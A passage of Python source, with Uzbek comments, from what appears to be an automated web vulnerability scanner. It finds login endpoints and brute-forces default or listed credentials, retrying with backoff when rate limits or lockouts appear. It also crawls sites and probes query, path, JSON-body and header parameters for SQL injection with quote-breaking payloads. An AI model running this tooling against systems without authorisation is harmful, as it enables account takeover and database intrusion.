            continue
        try:
            jr, _ = tgt.get(u)
            texts.append((jr.text or "")[:2000000])
        except Exception:  # noqa: BLE001
            continue
    blob = "\n".join(texts)
    eps, seen = [], set()

    def _add_ep(p):
        p = (p or "").strip()
        # query parametrlar ichida muhim maydonlar bo'lishi mumkin (masalan ?action=login)
        # shuning uchun FAQAT asset fayllarni va CDN'larni tashlaymiz, queryni saqlaymiz
        base = p.split("?")[0]
        low = base.lower()
        if not (1 < len(base) < 120) or low in seen:
            return
        # bundle/aktiv fayllar va tashqi CDN'larni tashlab yuboramiz
        if low.endswith((".js", ".css", ".png", ".jpg", ".svg", ".ico", ".woff", ".woff2", ".map")):
            return
        if low.startswith(("http://", "https://")) and urlparse(p).netloc != host:
            return
        seen.add(low); eps.append(p)

    # 1) nomi login/auth/... ga o'xshash yo'llar
    for m in EP_HINT_RE.finditer(blob):
        _add_ep(m.group(1))
    # 2) fetch()/axios/$.ajax/XHR ichidagi HAQIQIY URL'lar (nomi qanday bo'lsa ham — masalan
    #    'process.php', 'auth.php', '' (shu sahifa), '/' ...)
    for m in FETCH_URL_RE.finditer(blob):
        u = m.group(1)
        if u in ("", "#"):
            _add_ep("/")   # bo'sh URL -> shu sahifaga POST
        elif not u.startswith(("http", "//", "{", "$", "`", "+")):
            _add_ep(u if u.startswith("/") else "/" + u)
    ufs, pfs = [], []
    for m in FIELD_HINT_RE.finditer(blob):
        f = m.group(1)
        (pfs if PW_FIELD_RE.search(f) else ufs).append(f)
    ufs = list(dict.fromkeys(ufs))[:6]
    pfs = list(dict.fromkeys(pfs))[:6]
    # login tanasidagi doimiy maydonlar (action:'login' kabi) — birinchi endpoint atrofidan
    extras = {}
    for e in eps[:3]:
        extras.update(_extract_body_extras(blob, e))
        if extras:
            break
    # FormData ishlatilganini aniqlash — bu form encoding kerakligini bildiradi
    # `new FormData(` yoki `FormData(` login endpointi yaqinida bo'lsa enc=form
    preferred_enc = None
    for e in eps[:3]:
        name = e.rsplit("/", 1)[-1].split("?")[0] or e
        for _idx in range(4):
            _p = blob.find(name, _idx and (_p + len(name)))
            if _p == -1:
                break
            win = blob[max(0, _p - 500):_p + 700]
            if re.search(r"new\s+FormData\s*\(|FormData\s*\(", win):
                preferred_enc = "form"
                break
        if preferred_enc:
            break
    # Query parametrlar URL'ning o'zida saqlanadi (endpoint path'da) —
    # ularni body extras'ga qo'shish kerak emas, chunki server ularni URL'dan oladi
    if progress and (eps or ufs or pfs or extras):
        progress(f"JS'dan topildi: {len(eps)} endpoint, user={ufs[:3]} pass={pfs[:3]}"
                 + (f", qo'shimcha maydonlar={extras}" if extras else "")
                 + (f", encoding={preferred_enc}" if preferred_enc else ""))
    return eps[:12], ufs, pfs, extras, preferred_enc


def discover_api_login(tgt, progress=None, extra_paths=None, user_keys=None, pass_keys=None,
                       extras=None, preferred_enc=None):
    """API login endpointini topadi (SPA/REST). Saytning JS'idan olingan yo'llar birinchi
       sinaladi, so'ng umumiy ro'yxat. JSON va form-encoded ikkalasi tekshiriladi.
       extras — tanaga qo'shiladigan doimiy maydonlar (masalan action:'login').
       preferred_enc — JS'dan aniqlangan encoding ('form' agar FormData ishlatilsa).
       Kalit juftligini aniqlash check_default_creds_api'dagi cascade'ga qoldiriladi.
       {path, enc, user_keys, pass_keys, extras} yoki None qaytaradi."""
    from .access_verify import _login_attempt
    uks = list(dict.fromkeys((user_keys or []) + ["login", "username", "email", "user", "tel", "phone", "Phone"]))
    pks = list(dict.fromkeys((pass_keys or []) + ["password", "pass", "parol", "Password", "Parol"]))
    raw_paths = list(dict.fromkeys((extra_paths or []) + JSON_LOGIN_PATHS))
    # logout va noto'g'ri yo'llarni filtrlash, login yo'llarini birinchi qilish
    login_paths = []
    other_paths = []
    for _p in raw_paths:
        # Noto'g'ri yo'llarni o'tkazib yuborish (JS parser artefaktlari)
        if any(ch in _p for ch in "{}();,=") or len(_p) > 80:
            continue
        # logout endpointlarini o'tkazib yuborish
        if "logout" in _p.lower() or "signout" in _p.lower() or "sign-out" in _p.lower():
            continue
        # login/signin/auth yo'llarini birinchi qilish
        if any(kw in _p.lower() for kw in ("login", "signin", "sign-in", "auth")):
            login_paths.append(_p)
        else:
            other_paths.append(_p)
    paths = login_paths + other_paths
    extras = extras or {}
    # Encoding tartibini aniqlash: agar JS'da FormData ishlatilsa, form birinchi sinaladi
    enc_order = ("form", "json") if preferred_enc == "form" else ("json", "form")
    for p in paths:
        url = urljoin(tgt.base_url + "/", p.lstrip("/"))
        for enc in enc_order:
            try:
                r, _ = _login_attempt(tgt, url, "zz_probe_zz", "zz_probe_zz", uks, pks, enc, extras)
                # Rate limit — kutib qayta sinash
                if r.status_code == 429:
                    import time as _time; _time.sleep(3)
                    r, _ = _login_attempt(tgt, url, "zz_probe_zz", "zz_probe_zz", uks, pks, enc, extras)
            except Exception:  # noqa: BLE001
                continue
            ct = r.headers.get("content-type", "").lower()
            body0 = (r.text or "").lstrip()[:1]
            is_json = "json" in ct or body0 in "{["
            if r.status_code in (200, 201, 400, 401, 403, 422) and (is_json or enc == "form"):
                # form+200+html login sahifasining o'zi bo'lishi mumkin — faqat ishonchli belgilar
                if enc == "form" and not is_json and r.status_code not in (401, 403, 422, 302, 303):
                    continue
                if progress:
                    progress(f"API login topildi: {p} [{enc}] (status {r.status_code})")
                return {"path": p, "enc": enc, "user_keys": uks,
                        "pass_keys": pks, "extras": extras}
    return None


def check_default_creds_api(tgt: Target, plan, model, classes, res: ScanResult, threshold,
                            extra_creds=None, credlist=None, userlist=None, passlist=None,
                            brute=False, max_attempts=500, progress=None):
    """UNIVERSAL API default-cred tekshiruvi — har qanday target turiga moslashadi.
       plan — discover_api_login natijasi. Cascade yondashuv:
       1) Barcha kalitlar bilan → ko'p server qabul qiladi
       2) Har bir kalit juftligi alohida → strict serverlar uchun
       3) Rate limit → backoff bilan qayta urinish
       Birinchi muvaffaqiyatli kalit saqlanib, keyingilarga qayta ishlatiladi."""
    from .access_verify import verify_default_creds_json, _cascade_login, _login_attempt
    from .wordlists import build_candidates
    if isinstance(plan, str):
        plan = {"path": plan, "enc": "json", "user_keys": ["login", "username", "email", "user"],
                "pass_keys": ["password", "pass", "parol"], "extras": {}}
    api_path, enc = plan["path"], plan.get("enc", "json")
    uks, pks, extras = plan["user_keys"], plan["pass_keys"], plan.get("extras", {})
    url = urljoin(tgt.base_url + "/", api_path.lstrip("/"))
    creds = build_candidates(extra_creds, credlist, userlist, passlist, brute, max_attempts)
    res.log.append(f"API default-cred [{enc}]: {len(creds)} nomzod, kalitlar={uks[:3]}/{pks[:2]} ({api_path})"
                   + (f" + extras={extras}" if extras else ""))
    classes_l = list(classes)
    tried = 0
    # Birinchi muvaffaqiyatli kalit juftligi — keyingi urinishlarda qayta ishlatiladi
    confirmed_uk, confirmed_pk = None, None
    for u, p in creds:
        tried += 1
        if progress and tried % 25 == 0:
            progress(f"API default-cred urinish {tried}/{len(creds)} ...")
        try:
            if confirmed_uk:
                # Oldin aniqlangan kalit bilan tezkor sinash
                pr, _ = _login_attempt(tgt, url, u, p, [confirmed_uk], [confirmed_pk],
                                       enc, extras, single_key=True)
                used_uk, used_pk = confirmed_uk, confirmed_pk
            else:
                # Universal cascade — har bir kalit juftligini sinash
                pr, used_uk, used_pk = _cascade_login(tgt, url, u, p, uks, pks, enc, extras)
        except requests.RequestException:
            continue
        # Rate limit — backoff bilan qayta urinish
        if pr.status_code == 429 or LOCKOUT_RE.search(pr.text or ""):
            retried = False
            for backoff in (3, 6, 12):
                if progress:
                    progress(f"rate limit, {backoff}s kutilmoqda...")
                time.sleep(backoff)
                try:
                    pr, used_uk, used_pk = _cascade_login(tgt, url, u, p, uks, pks, enc, extras)
                except requests.RequestException:
                    break
                if pr.status_code != 429 and not LOCKOUT_RE.search(pr.text or ""):
                    retried = True
                    break
            if not retried:
                res.log.append(f"API default-cred: rate limit ({tried}-urinishda), to'xtatildi")
                break
        # Server qabul qildi (401/403) — shu kalit to'g'ri, saqlash
        if pr.status_code in (401, 403) and not confirmed_uk:
            confirmed_uk, confirmed_pk = used_uk, used_pk
            if progress:
                progress(f"kalit aniqlandi: {confirmed_uk}:{confirmed_pk}")
        # 400 + "required" bo'lmagan xato ham qabul qilingan deb hisoblanadi
        if pr.status_code == 400 and not confirmed_uk:
            body_low = (pr.text or "").lower()
            if not any(w in body_low for w in ("required", "talab", "kerak", "mandatory")):
                confirmed_uk, confirmed_pk = used_uk, used_pk
        # Muvaffaqiyat — darhol tekshirish
        if pr.status_code in (200, 201, 302, 303):
            if not confirmed_uk:
                confirmed_uk, confirmed_pk = used_uk, used_pk
            verify_uks = [confirmed_uk] + [k for k in uks if k != confirmed_uk]
            verify_pks = [confirmed_pk] + [k for k in pks if k != confirmed_pk]
            v = verify_default_creds_json(tgt, url, u, p, verify_uks, verify_pks, enc, extras)
            if v["confirmed"]:
                prob = [0.0] * len(classes_l)
                prob[classes_l.index("default_credential")] = 0.99
                _emit_access_finding(res, "default_credential", f"{api_path} [API {enc}: {u}/{p}]",
                                     f"API login ({enc}) — standart hisob '{u}'/'{p}' bilan kirish muvaffaqiyatli",
                                     prob, classes, False, v,
                                     extra={"topilgan login": u, "topilgan parol": p,
                                            "turi": f"API login ({enc})",
                                            "maydonlar": f"{confirmed_uk} / {confirmed_pk}"})
                break


def attempt_login(tgt, login_url, u, p, state):
    """CSRF/yashirin maydonlar bilan bitta login urinishi. state — urinishlar orasida qayta
       ishlatiladigan lug'at (token keshi). CSRF xatosida tokenni yangilab qayta urinadi.
       (response, dt, user_field, pass_field) qaytaradi."""
    if "action" not in state:
        state["action"], state["hidden"], state["uf"], state["pf"] = fetch_login_form(tgt, login_url)
    uf = state.get("uf") or "username"
    pf = state.get("pf") or "password"

    def _post():
        data = dict(state.get("hidden") or {})
        data[uf] = u
        data[pf] = p
        return tgt.post(state["action"] or login_url, data, headers=dict(AJAX_HEADERS))

    try:
        r, dt = _post()
    except requests.RequestException:
        raise
    # CSRF/token xatosi bo'lsa — sahifani qayta olib tokenni yangilab, bir marta qayta urinamiz
    if r.status_code in (403, 419) or CSRF_FAIL_RE.search(r.text[:2000] or ""):
        state["action"], state["hidden"], state["uf"], state["pf"] = fetch_login_form(tgt, login_url)
        uf = state.get("uf") or "username"
        pf = state.get("pf") or "password"
        try:
            r, dt = _post()
        except requests.RequestException:
            pass
    return r, dt, uf, pf


ID_PARAM_RE = re.compile(r"(^id$|_id$|^id_|uid|user|account|order|invoice|doc|file|num|pid|oid|key|ref)", re.I)
ID_PATH_RE = re.compile(r"/(users?|accounts?|orders?|invoices?|profiles?|documents?|files?|items?|"
                        r"records?|customers?|api)/(\d{1,9})(/|$)", re.I)

# PHP path-info pattern: auth.php/profile, index.php/admin/users, page.php/view/5
# PHP serverlar PATH_INFO orqali segment qiymatini $_SERVER['PATH_INFO'] ga qo'yadi
# va ko'pincha bu qiymat to'g'ridan-to'g'ri SQL so'roviga tushadi
# To'liq yo'lni ushlaydi: /sinov/auth.php va /profile
PHP_PATHINFO_RE = re.compile(r"((?:/[^/]*)*/[^/]*\.php)/([^?#]+)", re.I)

# --------------- UNIVERSAL SQLi: REST API va qo'shimcha endpoint probing ---------------
# Ommaviy REST/API yo'llar — SQLi uchun zondlash
REST_API_PATHS = [
    # Qidiruv — eng keng tarqalgan SQLi nuqtasi
    ("/search", "q", "query", "GET"),
    ("/search", "query", "query", "GET"),
    ("/search", "keyword", "query", "GET"),
    ("/search", "term", "query", "GET"),
    ("/api/search", "q", "query", "GET"),
    ("/api/search", "query", "query", "GET"),
    ("/api/v1/search", "q", "query", "GET"),
    # Ro'yxat/filtrlash
    ("/api/users", "id", "query", "GET"),
    ("/api/users", "search", "query", "GET"),
    ("/api/users", "filter", "query", "GET"),
    ("/api/users", "sort", "query", "GET"),
    ("/api/items", "id", "query", "GET"),
    ("/api/items", "category", "query", "GET"),
    ("/api/products", "id", "query", "GET"),
    ("/api/products", "category", "query", "GET"),
    ("/api/products", "search", "query", "GET"),
    ("/api/orders", "id", "query", "GET"),
    ("/api/v1/users", "id", "query", "GET"),
    ("/api/v1/items", "id", "query", "GET"),
    ("/api/v1/products", "id", "query", "GET"),
    # Ma'lumot olish
    ("/api/data", "id", "query", "GET"),
    ("/api/details", "id", "query", "GET"),
    ("/api/info", "id", "query", "GET"),
    ("/api/get", "id", "query", "GET"),
    # PHP uslubi
    ("/index.php", "id", "query", "GET"),
    ("/page.php", "id", "query", "GET"),
    ("/view.php", "id", "query", "GET"),
    ("/detail.php", "id", "query", "GET"),
    ("/product.php", "id", "query", "GET"),
    ("/news.php", "id", "query", "GET"),
    ("/article.php", "id", "query", "GET"),
    ("/category.php", "id", "query", "GET"),
    ("/item.php", "id", "query", "GET"),
    ("/user.php", "id", "query", "GET"),
    ("/show.php", "id", "query", "GET"),
    ("/content.php", "id", "query", "GET"),
    ("/gallery.php", "id", "query", "GET"),
    # O'zbekcha yo'llar
    ("/mahsulot", "id", "query", "GET"),
    ("/yangilik", "id", "query", "GET"),
    ("/maqola", "id", "query", "GET"),
    ("/foydalanuvchi", "id", "query", "GET"),
    ("/qidiruv", "q", "query", "GET"),
    ("/qidiruv", "so'z", "query", "GET"),
    # JSON API POST
    ("/api/query", "query", "json", "POST"),
    ("/api/filter", "filter", "json", "POST"),
    ("/api/data", "id", "json", "POST"),
    ("/graphql", "query", "json", "POST"),
]

# Injektsiya uchun HTTP sarlavhalar (ba'zi backendlar ularni SQL so'roviga qo'shadi)
INJECTABLE_HEADERS = [
    "X-Forwarded-For",
    "Referer",
    "X-Custom-IP-Authorization",
    "X-Original-URL",
    "User-Agent",
]

# Path-asosidagi SQLi uchun REST yo'l patternlari
REST_PATH_PATTERNS = re.compile(
    r"/(api/(?:v\d+/)?)?(?:users?|items?|products?|orders?|accounts?|profiles?|"
    r"customers?|records?|invoices?|documents?|posts?|articles?|news|categories?|"
    r"mahsulotlar?|foydalanuvchilar?|buyurtmalar?|maqolalar?|yangiliklar?)"
    r"/(\d{1,9})(?:/|$)", re.I
)


def discover_rest_endpoints(tgt, progress=None):
    """REST API va PHP endpointlarni zondlab, mavjud bo'lganlarini SQLi uchun qaytaradi.
    Faqat 200/301/302 javob bergan endpointlar sinaladi (404 → o'tkaziladi)."""
    found = []
    seen = set()
    base = tgt.base_url

    for path, param, where, method in REST_API_PATHS:
        key = (path, param, where)
        if key in seen:
            continue
        url = base + path
        try:
            if where == "json" and method == "POST":
                r, _ = tgt.send("POST", url, json={param: "1"})
            elif where == "query":
                r, _ = tgt.send(method, _set_param(url, param, "1"))
            else:
                r, _ = tgt.get(url + "?" + param + "=1")
            if r.status_code in (404, 405, 501):
                continue
            seen.add(key)
            found.append({"type": "sqli", "path": path, "param": param,
                          "where": where, "method": method})
        except Exception:  # noqa: BLE001
            continue
    if progress and found:
        progress(f"REST/API zondlash: {len(found)} ta mavjud endpoint aniqlandi")
    return found


def discover_path_sqli(tgt, progress=None):
    """Crawl paytida topilgan yoki REST API'da mavjud bo'lgan son-id segmentli
    yo'llarni path-asosidagi SQLi tekshirish uchun endpoint sifatida qaytaradi.
    Masalan: /api/users/5 → path segment '5' ga injektsiya."""
    found = []
    seen = set()
    base = tgt.base_url + "/"

    # Umumiy REST patternlarini tekshirish (1 dan 5 gacha id)
    test_resources = [
        "api/users", "api/items", "api/products", "api/orders", "api/accounts",
        "api/v1/users", "api/v1/items", "api/v1/products",
        "users", "items", "products", "orders",
        "api/posts", "api/articles", "api/news", "api/categories",
        "api/foydalanuvchilar", "api/mahsulotlar", "api/buyurtmalar",
    ]
    for res_path in test_resources:
        for test_id in ("1", "2"):
            url = base + res_path + "/" + test_id
            try:
                r, _ = tgt.get(url)
                if r.status_code in (404, 405, 501, 403):
                    continue
                # Muvaffaqiyatli javob → path injektsiya nomzodi
                key = res_path
                if key not in seen:
                    seen.add(key)
                    full_path = "/" + res_path + "/" + test_id
                    found.append({"type": "sqli", "path": full_path, "param": test_id,
                                  "where": "path", "method": "GET",
                                  "path_segment": test_id})
                break  # birinchi ishlagani kifoya
            except Exception:  # noqa: BLE001
                continue
    if progress and found:
        progress(f"Path-SQLi: {len(found)} ta son-segmentli endpoint aniqlandi")
    return found


def discover_php_pathinfo_sqli(tgt, progress=None):
    """PHP PATH_INFO orqali SQLi — crawl paytida topilgan .php/segment yo'llarni
    va base_url dagi PHP path-info segmentlarni injection uchun qaytaradi.
    HTTP so'rov yubormasdan — faqat crawl natijalaridan va base_url dan oladi.
    (discover_target_url_sqli allaqachon base_url ni tahlil qiladi, bu funksiya
    crawl paytida YANGI topilgan PHP path-info'larni qo'shadi.)"""
    found = []
    seen = set()
    base = tgt.base_url + "/"
    base_host = urlparse(tgt.base_url).netloc

    # Bosh sahifadagi .php/... havolalarini topish (1 ta HTTP so'rov)
    try:
        r, _ = tgt.get(base)
        html = r.text or ""
    except Exception:  # noqa: BLE001
        return found

    # Havolalar va form action'lardan PHP path-info yo'llarni yig'ish
    all_paths = set()
    for href, _ in LINK_HREF_RE.findall(html):
        if not href or href.startswith(("mailto:", "javascript:", "tel:", "#")):
            continue
        if href.startswith(("http://", "https://")):
            u = urlparse(href)
            if u.netloc != base_host:
                continue
            all_paths.add(u.path)
        else:
            all_paths.add(urlparse(urljoin(base, href)).path)

    for form_attrs, _ in FORM_RE.findall(html):
        attrs = {k.lower(): v for k, v in re.findall(r"""(\w+)\s*=\s*["']?([^"'\s>]+)""", form_attrs)}
        action = attrs.get("action", "")
        if action:
            all_paths.add(urlparse(urljoin(base, action)).path)

    # PHP path-info patternlarni ajratish va endpoint sifatida qo'shish
    for p in all_paths:
        m = PHP_PATHINFO_RE.search(p)
        if not m:
            continue
        for seg in m.group(2).split("/"):
            if not seg:
                continue
            key = (p, seg)
            if key in seen:
                continue
            seen.add(key)
            found.append({
                "type": "sqli", "path": p, "param": seg,
                "where": "path", "method": "GET", "path_segment": seg,
            })

    if progress and found:
        progress(f"PHP path-info SQLi: {len(found)} ta endpoint aniqlandi")
    return found


def discover_target_url_sqli(tgt, progress=None):
    """UNIVERSAL: sqlmap uslubida — target URL ning O'ZINI tahlil qilib, barcha
    mumkin bo'lgan injection nuqtalarini topadi. HTTP so'rov YUBORMASDAN —
    faqat URL va sahifa HTML tahlili.

    Strategiya:
    1) URL query parametrlari → har birini sinash
    2) PHP path-info → .php dan keyingi BARCHA segmentlar
    3) Raqamli path segmentlar → har birini sinash
    4) Sahifadagi formalar → BARCHA input maydonlari
    5) Sahifadagi havolalardan parametrlar yig'ish"""
    from .features import SQL_ERROR_RE
    found = []
    seen = set()

    parsed = urlparse(tgt.base_url)
    path = parsed.path or "/"
    segments = [s for s in path.split("/") if s]

    def _add(ep_path, param, where, method="GET", **extra):
        key = (ep_path.split("?")[0], param, where)
        if key not in seen:
            seen.add(key)
            entry = {"type": "sqli", "path": ep_path, "param": param,
                     "where": where, "method": method}
            if where == "path":
                entry["path_segment"] = extra.get("path_segment", param)
            found.append(entry)

    # ===== 1) URL query parametrlari =====
    if parsed.query:
        for p in parse_qs(parsed.query):
            _add(path, p, "query")

    # ===== 2) PHP path-info: .php dan keyingi BARCHA segmentlar =====
    php_m = PHP_PATHINFO_RE.search(path)
    if php_m:
        pathinfo = php_m.group(2)
        for seg in pathinfo.split("/"):
            if seg:
                _add(path, seg, "path", path_segment=seg)

    # ===== 3) Raqamli path segmentlar =====
    for seg in segments:
        if seg.isdigit():
            _add(path, seg, "path", path_segment=seg)

    # ===== 4) Sahifani BIR MARTA yuklash va tahlil qilish =====
    try:
        r, _ = tgt.get(tgt.base_url)
        html = r.text or ""
        status = r.status_code
    except Exception:  # noqa: BLE001
        html, status = "", 0

    if status and status not in (404, 405, 501):
        # 4a) Sahifadagi formalar — BARCHA input maydonlari (sqlmap uslubida)
        for form_attrs, fm in FORM_RE.findall(html):
            attrs = {k.lower(): v for k, v in re.findall(r"""(\w+)\s*=\s*["']?([^"'\s>]+)""", form_attrs)}
            action = attrs.get("action", "")
            method = attrs.get("method", "get").upper()
            form_path = urlparse(urljoin(tgt.base_url + "/", action)).path if action else path
            where = "body" if method == "POST" else "query"

            for inp in INPUT_RE.findall(fm):
                a = _input_attrs(inp)
                if a.get("type", "text").lower() in ("submit", "button", "file", "image", "reset"):
                    continue
                name = a.get("name", "")
                if name:
                    _add(form_path, name, where, method)

        # 4b) select/textarea maydonlari
        for sel_match in re.findall(r'<(?:select|textarea)\b[^>]*name\s*=\s*["\']?([^"\'>\s]+)', html, re.I):
            _add(path, sel_match, "body", "POST")

        # 4c) Passiv SQL xato aniqlash
        if SQL_ERROR_RE.search(html):
            if progress:
                progress(f"⚠️ Target sahifada SQL xatosi aniqlandi!")

        # 4d) Havolalardan parametr va path-info yig'ish
        for href, _ in LINK_HREF_RE.findall(html):
            if not href or href.startswith(("mailto:", "javascript:", "tel:", "#")):
                continue
            if href.startswith(("http://", "https://")):
                u = urlparse(href)
                if u.netloc != parsed.netloc:
                    continue
            else:
                u = urlparse(urljoin(tgt.base_url + "/", href))
            for p in parse_qs(u.query):
                _add(u.path, p, "query")
            lm = PHP_PATHINFO_RE.search(u.path or "")
            if lm:
                for seg in lm.group(2).split("/"):
                    if seg:
                        _add(u.path, seg, "path", path_segment=seg)
            for seg in (u.path or "").split("/"):
                if seg and seg.isdigit():
                    _add(u.path, seg, "path", path_segment=seg)

    if progress and found:
        progress(f"Universal URL tahlil: {len(found)} ta injection nuqtasi aniqlandi")
    return found


def discover_header_sqli(tgt, url=None, progress=None):
    """Sarlavha orqali SQLi — ba'zi backendlar X-Forwarded-For, Referer, User-Agent ni
    to'g'ridan-to'g'ri SQL so'roviga qo'shadi. Bosh sahifada tekshiriladi."""
    from .features import SQL_ERROR_RE
    target_url = url or (tgt.base_url + "/")
    found = []
    # Bazaviy javob
    try:
        base_r, _ = tgt.get(target_url)
        base_body = base_r.text
    except Exception:  # noqa: BLE001
        return found
    if SQL_ERROR_RE.search(base_body):
        return found  # asl sahifada SQL xato bor — false positive bo'lishi mumkin

    # Xato chaqiruvchi payloadlar — sintaktik buzilish uchun
    header_payloads = ["1'", "1\"", "1')", "1' --"]
    for header in INJECTABLE_HEADERS:
        for payload in header_payloads:
            try:
                r, _ = tgt.send("GET", target_url, headers={header: payload})
                if SQL_ERROR_RE.search(r.text) and not SQL_ERROR_RE.search(base_body):
                    found.append({"type": "sqli", "path": urlparse(target_url).path or "/",
                                  "param": header, "where": "header", "method": "GET"})
                    if progress:
                        progress(f"Header-SQLi: {header} sarlavhasida SQL xato aniqlandi!")
                    break  # shu header'da topildi — keyingi payload kerak emas
            except Exception:  # noqa: BLE001
                continue
    return found


def discover_json_body_sqli(tgt, progress=None):
    """API endpointlarga JSON tanasida parametr jo'natib, SQL xatosini qidiradi.
    POST /api/... ga {param: "1'"} yuborib xatoni tekshiradi."""
    from .features import SQL_ERROR_RE
    found = []
    seen = set()
    base = tgt.base_url

    # POST qabul qiladigan API yo'llari
    json_api_paths = [
        "/api/query", "/api/filter", "/api/data", "/api/search",
        "/api/users", "/api/items", "/api/products", "/api/orders",
        "/api/v1/query", "/api/v1/filter", "/api/v1/data", "/api/v1/search",
        "/api/v1/users", "/api/v1/items", "/api/v1/products",
        "/graphql",
    ]
    json_params = ["id", "query", "search", "filter", "name", "user_id",
                   "email", "username", "category", "sort", "order_by"]

    for path in json_api_paths:
        url = base + path
        # Avval oddiy so'rov bilan endpoint mavjudligini tekshirish
        try:
            r, _ = tgt.send("POST", url, json={"test": "1"})
            if r.status_code in (404, 405, 501):
                continue
        except Exception:  # noqa: BLE001
            continue
        base_body = r.text

        for param in json_params:
            key = (path, param)
            if key in seen:
                continue
            try:
                r2, _ = tgt.send("POST", url, json={param: "1'"})
                if SQL_ERROR_RE.search(r2.text) and not SQL_ERROR_RE.search(base_body):
                    seen.add(key)
                    found.append({"type": "sqli", "path": path, "param": param,
                                  "where": "json", "method": "POST"})
                    if progress:
                        progress(f"JSON-SQLi: {path} [{param}] da SQL xato aniqlandi!")
                    break  # shu endpointda bitta topildi — keyingisiga o'tamiz
            except Exception:  # noqa: BLE001
                continue
    if progress and found:
        progress(f"JSON body SQLi: {len(found)} ta zaif endpoint aniqlandi")
    return found


def discover_params(tgt, progress=None, max_params=40, depth=2, max_pages=40, seeds=None, idor_out=None):
    """Saytni REKURSIV (BFS, bir necha qavat) kezib, formalar va havolalardagi parametrlarni topadi.
    SQLi uchun endpoint ro'yxatini qaytaradi: {type:sqli, path, param, where, method}.
    seeds — qo'shimcha boshlang'ich URL'lar (masalan login'dan keyingi /dashboard).
    idor_out — berilsa, shu crawl davomida IDOR nomzodlari (son id/yo'l segmenti) qo'shiladi."""
    from collections import deque
    base = tgt.base_url + "/"
    base_host = urlparse(tgt.base_url).netloc
    found, seen = [], set()
    idor_seen = set()

    def add_idor(path, param, where, own):
        if idor_out is None:
            return
        key = (path.split("?")[0], param, where)
        if key in idor_seen:
            return
        idor_seen.add(key)
        idor_out.append({"type": "idor", "path": path.split("?")[0], "param": param,
                         "where": where, "own": own})

    def scan_url_for_idor(u):
        # son qiymatli query id'lari
        for p, vals in parse_qs(u.query).items():
            if ID_PARAM_RE.search(p) and vals and str(vals[0]).isdigit():
                add_idor(u.path, p, "query", int(vals[0]))
        # yo'ldagi son segmentlar (/users/5, /orders/1001)
        m = ID_PATH_RE.search(u.path or "")
        if m:
            add_idor(u.path, "id", "path", int(m.group(2)))
    visited = set()
    queue = deque([("/", 0)])
    for s in (seeds or []):
        if not s:
            continue
        try:
            u = urlparse(s)
            if (u.netloc and u.netloc != base_host):
                continue
            p = (u.path or "/") + (("?" + u.query) if u.query else "")
            queue.append((p, 0))
        except Exception:  # noqa: BLE001
            continue

    # logout/signout havolalarini kezmaymiz — aks holda sessiya tugab, login
    # ortidagi sahifalar tekshiruvi buziladi (va keraksiz so'rov)
    LOGOUT_RE = re.compile(r"(log\s*-?out|sign\s*-?out|chiqish|/logout|/signout)", re.I)

    def internal(href):
        if not href or href.startswith(("mailto:", "javascript:", "tel:", "#", "data:")):
            return None
        if LOGOUT_RE.search(href):
            return None
        if href.startswith(("http://", "https://")):
            if urlparse(href).netloc != base_host:
                return None
            return href
        return urljoin(base, href.lstrip("/"))

    def add(path, param, where, method="GET"):
        key = (path.split("?")[0], param, where)
        if param and key not in seen and len(found) < max_params:
            seen.add(key)
            entry = {"type": "sqli", "path": path.split("?")[0], "param": param,
                     "where": where, "method": method}
            if where == "path":
                entry["path_segment"] = param
            found.append(entry)

    pages_crawled = 0
    while queue and pages_crawled < max_pages:
        url, d = queue.popleft()
        norm = url.split("#")[0]
        if norm in visited:
            continue
        visited.add(norm)
        try:
            resp = tgt.s.get(urljoin(base, norm.lstrip("/")) if not norm.startswith("http") else norm,
                             timeout=tgt.timeout, allow_redirects=True)
            html = resp.text
        except Exception:  # noqa: BLE001
            continue
        pages_crawled += 1
        # joriy URL query parametrlari
        qu = urlparse(norm)
        for p in parse_qs(qu.query):
            add(qu.path, p, "query")
        scan_url_for_idor(qu)
        # Joriy sahifaning PHP PATH_INFO segmentlarini ham tekshirish
        php_m = PHP_PATHINFO_RE.search(qu.path or "")
        if php_m:
            pathinfo_segs = [s for s in php_m.group(2).split("/") if s]
            for seg in pathinfo_segs:
                add(qu.path, seg, "path", "GET")
        # havolalar: parametrlarni yig'ish + keyingi qavatга qo'shish
        for href, _ in LINK_HREF_RE.findall(html):
            full = internal(href)
            if not full:
                continue
            u = urlparse(full)
            for p in parse_qs(u.query):
                add(u.path, p, "query")
            scan_url_for_idor(u)
            # PHP PATH_INFO: .php/segment havolalarini injectable sifatida yig'ish
            php_m = PHP_PATHINFO_RE.search(u.path or "")
            if php_m:
                php_script = php_m.group(1)
                pathinfo_segs = [s for s in php_m.group(2).split("/") if s]
                for seg in pathinfo_segs:
                    add(u.path, seg, "path", "GET")
            nxt = u.path + (("?" + u.query) if u.query else "")
            if d < depth and (u.path or "/") not in {urlparse(v).path for v in visited}:
                queue.append((nxt or "/", d + 1))
        # formalar
        for form_attrs, fm in FORM_RE.findall(html):
            attrs = {k.lower(): v for k, v in FORM_ATTR_RE.findall(form_attrs)}
            action = attrs.get("action") or qu.path or "/"
            method = attrs.get("method", "get").upper()
            where = "body" if method == "POST" else "query"
            for inp in INPUT_RE.findall(fm):
                a = _input_attrs(inp)
                if a.get("type", "text").lower() in ("submit", "button", "password", "hidden", "checkbox", "radio", "file"):
                    continue
                if a.get("name"):
                    add("/" + action.lstrip("/"), a["name"], where, method)
    if progress and found:
        progress(f"{len(found)} ta parametr {pages_crawled} sahifadan topildi (crawl depth={depth})")
    return found


def _auto_endpoints(tgt, res=None, progress=None, seeds=None, include_login=True, include_nosqli=True):
    """endpoints berilmagan bo'lsa — nishondan avtomatik tuzadi (login + parametrlarni topish).
       seeds — qo'shimcha crawl urug'lari (login ortidagi qo'nish sahifasi).
       include_login/include_nosqli — 2-bosqichda (sessiya bilan) qayta zondlashni o'tkazib
       yuborish uchun (ular autentifikatsiyaga bog'liq emas, 1-bosqichda bajarilgan)."""
    eps = []

    # ===== UNIVERSAL: target URL'ni sqlmap uslubida tahlil qilish (ENG BIRINCHI) =====
    # Hardcoded ro'yxatlarga tayanmasdan, URL'ning o'zini parchalab injection nuqtalarini topadi
    target_url_eps = discover_target_url_sqli(tgt, progress)
    if target_url_eps:
        eps += target_url_eps
        if res is not None:
            res.log.append(f"Universal URL tahlil: {len(target_url_eps)} ta injection nuqtasi: "
                           + ", ".join(f"{e['path']}[{e['param']},{e['where']}]" for e in target_url_eps[:10]))

    login = discover_login(tgt, progress) if include_login else None
    if login:
        eps.append({"type": "auth", "path": login})
        if res is not None:
            res.log.append(f"login sahifasi avtomatik topildi: {login}")
